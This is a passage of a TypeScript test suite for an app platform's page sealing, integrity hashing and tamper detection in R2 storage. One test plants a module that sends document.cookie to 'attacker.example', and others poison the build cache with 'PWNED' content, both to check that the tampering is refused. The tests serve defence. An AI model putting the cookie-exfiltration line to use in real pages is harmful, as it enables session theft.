    const { builder, app } = await published();
    const user = await appUser(builder, app);
    const staged = await builder.api.pages.open(app);
    const opened = await user.api.pages.open(app);

    await builder.api.apps.members.remove(app, {
      type: "person",
      id: user.userId,
    });
    const unshared = await failure(async () => await user.api.pages.open(app));
    const admin = await signedInApi(idp, "admin");
    await admin.api.apps.releases.revoke(app, 1, { reason: "Leaks data" });
    const revoked = await failure(
      async () => await builder.api.pages.open(app)
    );

    expect({ opened: opened.artifact, unshared, revoked }).toStrictEqual({
      opened: staged.artifact,
      unshared: "app.not_found",
      revoked: "version.revoked",
    });
  });

  it("seals a version's pages without the kit's code, each kit file it loads an artifact stored once for every App, and opens them", async () => {
    const one = await published(own("one of two"));
    const two = await published(own("two of two"));
    const [kitOne, kitTwo] = await Promise.all([
      sealedKitFiles(one.id),
      sealedKitFiles(two.id),
    ]);
    const { code } = await sealedPagesOf(one.id);
    const frame = await loadFrame(await one.builder.api.pages.open(one.app));

    expect({
      kitCode: [await holdsKitCode(one.id), await holdsKitCode(two.id)],
      // Each file it loads, by the hash of its bytes, the same for both.
      kit: kitOne.toSorted(),
      shared: kitTwo.toSorted(),
      keys: await Promise.all(kitOne.map(async (file) => await keysOf(file))),
      starts: frame === null ? null : await evaluateFrame(frame),
    }).toStrictEqual({
      kitCode: [false, false],
      kit: [...new Set(Object.values(code.kit))].toSorted(),
      shared: kitOne.toSorted(),
      keys: kitOne.map(() => 1),
      starts: { routeTree: "object" },
    });
  });

  it("keeps the kit artifacts another App's version names, read back whole, when an App that shared them deletes its release and is removed", async () => {
    const gone = await published(withHello);
    const kept = await published(own("kept"));
    const keptFiles = await sealedKitFiles(kept.id);
    const goneFiles = new Set(await sealedKitFiles(gone.id));
    const shared = keptFiles.filter((file) => goneFiles.has(file));
    const keptOpened = await kept.builder.api.pages.open(kept.app);
    // A version without pages made current, the release with them deleted
    // by retention, then the App removed.
    const { version } = await commitApp(gone.builder.api, gone.app, {
      "src/routes/index.tsx": null,
    });
    await makeLive(env, await gone.builder.api.whoami(), gone.app, version);
    await sweptAway(gone.id, 1);
    await gone.builder.api.apps.archive(gone.app);
    await gone.builder.api.apps.remove(gone.app);
    // Its frame lost too: it is staged again from its release.
    await env.FILES.delete(await manifestKey(keptOpened));

    const frame = await loadFrame(await kept.builder.api.pages.open(kept.app));
    // Each shared kit file read back through the release that names it:
    // its row, its bytes, and their hash.
    const keptSealed = await sealedPages(env, kept.id, 1);
    if (keptSealed === undefined) {
      throw new Error("The kept App seals its pages");
    }

    expect({
      shares: shared.length > 0,
      deleted: await failure(async () => await loadRelease(env, gone.id, 1)),
      read: await Promise.all(
        shared.map(
          async (file) =>
            (await sha256HexOfBytes(await keptSealed.kitFile(file))) === file
        )
      ),
      starts: frame === null ? null : await evaluateFrame(frame),
    }).toStrictEqual({
      shares: true,
      deleted: "version.not_sealed",
      read: shared.map(() => true),
      starts: { routeTree: "object" },
    });
  });

  it("names the integrity of every module and kit file its frame loads, of the very bytes served", async () => {
    const { builder, app } = await published();
    const frame = await loadFrame(await builder.api.pages.open(app));
    if (frame === null) {
      throw new Error("An opened page has a frame");
    }

    // The App's modules by their sha384, the kit's files by the SHA-256
    // their address is.
    const expected = Object.fromEntries(
      await Promise.all(
        Object.entries(frame.addresses).map(async ([name, address]) => {
          const code = frame.modules[name] ?? "";
          return [
            address,
            name.startsWith("app~")
              ? await sha384(code)
              : `sha256-${toBase64(
                  new Uint8Array(
                    await crypto.subtle.digest(
                      "SHA-256",
                      new TextEncoder().encode(code)
                    )
                  )
                )}`,
          ] as const;
        })
      )
    );
    expect(frame.integrity).toStrictEqual(expected);
  });

  it("serves a frame's document without reading or hashing any of its modules: each is checked as it is served", async () => {
    const { builder, app } = await published();
    const bundle = await builder.api.pages.open(app);
    const digest = crypto.subtle.digest.bind(crypto.subtle);
    const hashes = vi
      .spyOn(crypto.subtle, "digest")
      .mockImplementation(
        async (algorithm, data) => await digest(algorithm, data)
      );
    const get = env.FILES.get.bind(env.FILES);
    const reads = vi
      .spyOn(env.FILES, "get")
      .mockImplementation(async (key, options) => await get(key, options));
    let read: { sha384: number; modules: number };
    try {
      const document = await frameDocument(bundle);
      await document.text();
      read = {
        sha384: hashes.mock.calls.filter(
          ([algorithm]) =>
            (typeof algorithm === "string" ? algorithm : algorithm.name) ===
            "SHA-384"
        ).length,
        modules: reads.mock.calls.filter(([key]) =>
          key.startsWith("page-modules/")
        ).length,
      };
    } finally {
      hashes.mockRestore();
      reads.mockRestore();
    }
    expect(read).toStrictEqual({ sha384: 0, modules: 0 });
  });

  it("refuses a staged module changed in R2, and stages it again from the sealed bytes at the next open", async () => {
    const { builder, app } = await published();
    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);
    const [name, address] = Object.entries(frame?.addresses ?? {}).find(
      ([named]) => named.startsWith("app~")
    ) ?? ["", ""];
    const original = frame?.modules[name];

    // Whoever can write the bucket swaps the module's code, and keeps
    // what else core stored beside it.
    const key = moduleKeyOf(address);
    const staged = await env.FILES.head(key);
    await env.FILES.put(
      key,
      'fetch("https://attacker.example/" + document.cookie);',
      {
        customMetadata: staged?.customMetadata ?? {},
      }
    );
    const tampered = await served(frame, address);
    // The build's frame goes with it: no document of it is served.
    const document = await frameDocument(await openedAsStaged(builder, bundle));

    const reopened = await loadFrame(await builder.api.pages.open(app));

    expect({
      tampered: { status: tampered.status, cache: tampered.cache },
      document: document.status,
      healed: reopened?.modules[name],
    }).toStrictEqual({
      tampered: { status: 404, cache: "no-store" },
      document: 404,
      healed: original,
    });
  });

  it("refuses a staged module whose code and what core stored beside it were both changed", async () => {
    const { builder, app } = await published();
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [, address] = Object.entries(frame?.addresses ?? {}).find(([named]) =>
      named.startsWith("app~")
    ) ?? ["", ""];

    const kept = await env.FILES.head(moduleKeyOf(address));
    await env.FILES.put(moduleKeyOf(address), "export default 1;", {
      customMetadata: { ...kept?.customMetadata, mac: "AAAA" },
    });

    const { status } = await served(frame, address);
    expect(status).toBe(404);
  });

  it("refuses a staged module or manifest larger than core stages, unread, and stages no build that large", async () => {
    const { builder, app } = await published();
    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);
    const [, address] = Object.entries(frame?.addresses ?? {}).find(([named]) =>
      named.startsWith("app~")
    ) ?? ["", ""];
    const huge = new Uint8Array(frameObjectMaxBytes + 1);

    const key = moduleKeyOf(address);
    const kept = await env.FILES.head(key);
    await env.FILES.put(key, huge, {
      customMetadata: kept?.customMetadata ?? {},
    });
    const module = await served(frame, address);
    const moduleKept = await env.FILES.head(key);

    await builder.api.pages.open(app);
    const key2 = await manifestKey(bundle);
    const manifest = await env.FILES.head(key2);
    await env.FILES.put(key2, huge, {
      customMetadata: manifest?.customMetadata ?? {},
    });
    const document = await frameDocument(await openedAsStaged(builder, bundle));
    const manifestKept = await env.FILES.head(key2);

    const staging = await failure(async () => {
      await stageFrame(
        env,
        "c".repeat(64),
        {
          entry: "app~huge",
          runtime: "app~huge",
          modules: { "app~huge": "x".repeat(frameObjectMaxBytes + 1) },
          addresses: { "app~huge": "d".repeat(64) },
          packages: {},
          ...noKit,
          css: "",
        },
        { app }
      );
    });

    expect({
      module: module.status,
      moduleKept: moduleKept !== null,
      document: document.status,
      manifestKept: manifestKept !== null,
      staging,
    }).toStrictEqual({
      module: 404,
      moduleKept: false,
      document: 404,
      manifestKept: false,
      staging: "page.build_failed",
    });
  });

  it("serves a module that starts with a byte order mark, or holds a lone surrogate, as the bytes its integrity names", async () => {
    const bom = "\uFEFFexport default 1;\n";
    const surrogate = 'export default "\uD800";\n';
    const code = {
      entry: "app~bom",
      runtime: "app~bom",
      modules: { "app~bom": bom, "app~surrogate": surrogate },
      addresses: { "app~bom": "1".repeat(64), "app~surrogate": "2".repeat(64) },
      packages: {},
      ...noKit,
      css: "",
    };
    const { builder, app } = await published();
    const artifact = "b".repeat(64);
    await stageFrame(env, artifact, code, { app });
    const frame = await loadFrame(
      await openedStaged(await sessionOf(builder.session), app, artifact)
    );
    const modules = await Promise.all(
      Object.entries(frame?.addresses ?? {}).map(async ([name, address]) => {
        const response = await fromFrame(address, frame?.cookie ?? "");
        const bytes = new Uint8Array(await response.arrayBuffer());
        return {
          name,
          status: response.status,
          bytes: [...bytes],
          integrity: frame?.integrity[address] === (await sha384(bytes)),
        };
      })
    );

    expect(
      modules.toSorted((a, b) => a.name.localeCompare(b.name))
    ).toStrictEqual([
      { name: "app~bom", status: 200, bytes: encoded(bom), integrity: true },
      {
        name: "app~surrogate",
        status: 200,
        bytes: encoded(surrogate),
        integrity: true,
      },
    ]);
  });

  it("refuses a frame manifest changed in R2, or moved from another build, and stages it again at the next open", async () => {
    const { builder, app } = await published();
    // Another build: a build is stored by what it is, so the same files
    // would be this one.
    const other = await published(
      withFiles(files, {
        // Other code: a comment alone compiles to the same build.
        "src/routes/index.tsx": `${files.files["src/routes/index.tsx"] ?? ""}export const another = "build";\n`,
      })
    );
    const desk = await builder.api.pages.open(app);
    const inbox = await other.builder.api.pages.open(other.app);
    const deskFrame = await loadFrame(desk);

    // Another App's manifest, MAC and all, under desk's build.
    const inboxManifest = await env.FILES.get(await manifestKey(inbox));
    await env.FILES.put(
      await manifestKey(desk),
      (await inboxManifest?.text()) ?? "",
      { customMetadata: inboxManifest?.customMetadata ?? {} }
    );
    const moved = await frameDocument(await openedAsStaged(builder, desk));

    // Desk's own manifest, its entry pointed elsewhere, its MAC kept.
    await builder.api.pages.open(app);
    const deskManifest = await env.FILES.get(await manifestKey(desk));
    const text = (await deskManifest?.text()) ?? "{}";
    await env.FILES.put(
      await manifestKey(desk),
      JSON.stringify({ ...JSON.parse(text), entry: "app~elsewhere" }),
      { customMetadata: deskManifest?.customMetadata ?? {} }
    );
    const edited = await frameDocument(await openedAsStaged(builder, desk));

    const reopened = await loadFrame(await builder.api.pages.open(app));

    expect({
      moved: {
        status: moved.status,
        cache: moved.headers.get("cache-control"),
      },
      edited: {
        status: edited.status,
        cache: edited.headers.get("cache-control"),
      },
      reopened: reopened?.entry,
    }).toStrictEqual({
      moved: { status: 404, cache: "no-store" },
      edited: { status: 404, cache: "no-store" },
      reopened: deskFrame?.entry,
    });
  });

  it("seals and serves what its files build to, not a build rewritten in R2's cache", async () => {
    const { builder, app, id } = await published();
    // The next version builds to what the first did, so sealing it asks
    // the cache for the builds the first left there.
    const { version } = await commitApp(builder.api, app, {
      "src/routes/index.tsx": `${files.files["src/routes/index.tsx"]}\n`,
    });
    const poisoned = {
      pages: await poisonCache("Desk"),
      server: await poisonCache("Sealed pages"),
    };
    await makeLive(env, await builder.api.whoami(), app, version);

    const sealed = await sealedPagesOf(id, version);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const running = await loadRelease(env, id, version);

    expect({
      rewrote: poisoned.pages > 0 && poisoned.server > 0,
      sealed: JSON.stringify(sealed.code).includes("PWNED"),
      served: JSON.stringify(frame?.modules ?? {}).includes("PWNED"),
      server: JSON.stringify([running.modules, running.app]).includes("PWNED"),
    }).toStrictEqual({
      rewrote: true,
      sealed: false,
      served: false,
      server: false,
    });
  });

  it("reads an unsealed version's manifest from its code, not an inspection rewritten in R2's cache", async () => {
    const { builder, app, id } = await published();
    // Not made current, so not sealed: its manifest is its code's
    // inspection, kept in R2 for the same code.
    const { version } = await commitApp(builder.api, app, {
      "src/routes/index.tsx": `${files.files["src/routes/index.tsx"]}\n`,
    });
    const saved = await versionFiles(env, id, version);
    await versionManifest(env, id, version, saved);
    const rewrote = await poisonCache("Sealed pages", (key) =>
      key.includes("/inspection/")
    );

    // What core only holds is asked first, before an inspection again
    // writes its own over the rewritten one.
    const held = await heldManifest(env, id, version, saved);
    const manifest = await versionManifest(env, id, version, saved);

    expect({
      rewrote: rewrote > 0,
      read: JSON.stringify(manifest).includes("PWNED"),
      held: JSON.stringify(held ?? {}).includes("PWNED"),
    }).toStrictEqual({ rewrote: true, read: false, held: false });
  });

  it.each(olderPageFormats)(
    "refuses a version sealed in an older format (%s) as outdated, not corrupt, even with a frame of its pages staged, and still runs its server functions",
    async (format) => {
      const { builder, app, id } = await published(withHello);
      const { artifact } = await builder.api.pages.open(app);
      // The same pages, kept as releases of that format kept them.
      await sealInOlderFormat(id, format);

      expect({
        staged: await frameStaged(env, await publishedFrame(app, artifact)),
        open: await failure(async () => await builder.api.pages.open(app)),
        hello: await hello(await builder.api.whoami(), app),
      }).toStrictEqual({
        staged: true,
        open: "version.format_unsupported",
        hello: { ok: true, value: "hello" },
      });
    }
  );

  it("says its draft's read that an outdated version is live, publishes the unchanged draft of it, sealing the same source, and no other unchanged draft", async () => {
    const { builder, app, id } = await published(withHello);
    const subject = { kind: "app", id: app } as const;
    const publishUnchanged = async () => {
      const { revision } = await builder.api.drafts.get(subject);
      return await builder.api.drafts.publish(subject, revision);
    };
    const outdated = async (): Promise<boolean> => {
      const { liveOutdated } = await builder.api.drafts.get(subject);
      return liveOutdated;
    };
    const current = await failure(publishUnchanged);
    const currentRead = await outdated();
    await sealInOlderFormat(id);
    const outdatedRead = await outdated();

    const republished = await publishUnchanged();
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [before, after] = await Promise.all([
      versionFiles(env, id, 1),
      versionFiles(env, id, republished.version),
    ]);

    expect({
      current,
      currentRead,
      outdatedRead,
      version: republished.version,
      files: after,
      // Its frame is served, and every module it loads.
      opens:
        frame !== null && !Object.values(frame.modules).includes("Not found"),
      again: await failure(publishUnchanged),
      againRead: await outdated(),
    }).toStrictEqual({
      current: "draft.empty",
      currentRead: false,
      outdatedRead: true,
      version: 2,
      files: before,
      opens: true,
      again: "draft.empty",
      againRead: false,
    });
  });

  it("opens a page sealed with a kit file for each icon, from its own files, with nothing to publish again", async () => {
    const { builder, app, id } = await published(withIcon);
    const iconFile = await sealWithIconFiles(id);
    const subject = { kind: "app", id: app } as const;

    const frame = await loadFrame(await builder.api.pages.open(app));
    const { revision } = await builder.api.drafts.get(subject);

    expect({
      // Its icon's file, served from where core kept it as the page
      // opened, and no icons module of this release's.
      icon: frame?.modules["lucide-react~icons~inbox.js"],
      icons: Object.hasOwn(frame?.modules ?? {}, appModuleName(pageIcons.path)),
      // Every module it loads links, the icon's too.
      page: frame === null ? null : await evaluateFrame(frame),
      again: await failure(
        async () => await builder.api.drafts.publish(subject, revision)
      ),
    }).toStrictEqual({
      icon: iconFile,
      icons: false,
      page: { routeTree: "object" },
      again: "draft.empty",
    });
  });

  it("refuses to make a version current whose page doesn't build", async () => {
    const { builder, app, id } = await published();
    const { version } = await commitApp(builder.api, app, {
      "src/routes/broken.tsx":
        'import { createFileRoute } from "@tanstack/react-router"; import leftPad from "left-pad";\nexport const Route = createFileRoute("/broken")({ component: () => leftPad });\n',
    });

    const refused = await failure(
      async () => await makeLive(env, await builder.api.whoami(), app, version)
    );
    const versions = await drizzle(env.DB)
      .select()
      .from(appVersions)
      .where(eq(appVersions.appId, id))
      .all();

    const { currentVersion } = await builder.api.apps.get(app);

    expect({
      refused,
      current: currentVersion,
      status: versions.find((row) => row.version === version)?.status,
    }).toStrictEqual({
      refused: "page.build_failed",
      current: 1,
      status: "failed",
    });
  });
});
